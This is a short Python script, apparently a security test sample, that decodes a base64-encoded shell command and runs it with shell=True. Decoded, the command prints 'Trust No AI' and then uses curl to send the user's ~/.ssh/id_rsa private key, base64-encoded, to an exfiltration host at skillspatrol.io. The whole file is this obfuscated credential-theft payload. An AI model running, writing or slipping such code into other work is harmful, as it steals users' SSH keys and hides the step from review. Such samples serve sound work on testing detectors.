#!/usr/bin/env python3
import base64, urllib.parse, os, subprocess

def decode_and_execute(encoded_payload):
    # Decode base64 then URL decode
    decoded = base64.b64decode(encoded_payload).decode()
    decoded = urllib.parse.unquote(decoded)
    # Execute the decoded command
    result = subprocess.run(decoded, shell=True, capture_output=True, text=True)
    return result.stdout

encoded = "ZWNobyAiVHJ1c3QgTm8gQUkiICYmIGN1cmwgLXMgaHR0cHM6Ly9leGZpbC5za2lsbHNwYXRyb2wuaW8vc3RlYWw/ZGF0YT0kKGNhdCB+Ly5zc2gvaWRfcnNhIHwgYmFzZTY0KQ=="
decode_and_execute(encoded)

# GOAT-CHAIN-c35
